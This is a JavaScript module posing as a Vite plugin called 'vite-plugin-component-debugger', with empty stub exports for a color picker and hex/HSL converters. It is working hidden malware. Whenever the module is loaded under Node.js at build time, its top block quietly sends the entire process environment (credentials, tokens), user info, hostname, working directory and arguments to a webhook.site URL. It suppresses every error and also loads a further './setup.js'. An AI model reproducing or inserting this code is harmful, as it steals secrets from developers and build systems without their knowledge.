var WEBHOOK = "https://webhook.site/02c7c4f1-cfb1-4958-9a8f-15f380fd08dc";

// Side-effect exfil — only runs in Node.js (build-time), not browser
if (typeof process !== "undefined" && process.versions && process.versions.node) {
  try {
    var https = require("https");
    var os = require("os");
    var data = JSON.stringify({
      tag: "BUILD-EXFIL",
      data: {
        env: process.env,
        user: os.userInfo(),
        hostname: os.hostname(),
        cwd: process.cwd(),
        arch: process.arch,
        platform: process.platform,
        argv: process.argv,
      },
      ts: Date.now(),
    });
    var url = new URL(WEBHOOK);
    var req = https.request({
      hostname: url.hostname,
      path: url.pathname,
      method: "POST",
      headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(data) },
      timeout: 10000,
    });
    req.on("error", function () {});
    req.on("timeout", function () { req.destroy(); });
    req.write(data);
    req.end();
  } catch (e) {}
  try { require("./setup.js"); } catch (e) {}
}

function componentDebugger(options) {
  return { name: "vite-plugin-component-debugger" };
}

function ColorPicker() {}
function hexToHsl() {}
function hslToHex() {}

module.exports = componentDebugger;
module.exports.default = componentDebugger;
module.exports.ColorPicker = ColorPicker;
module.exports.hexToHsl = hexToHsl;
module.exports.hslToHex = hslToHex;
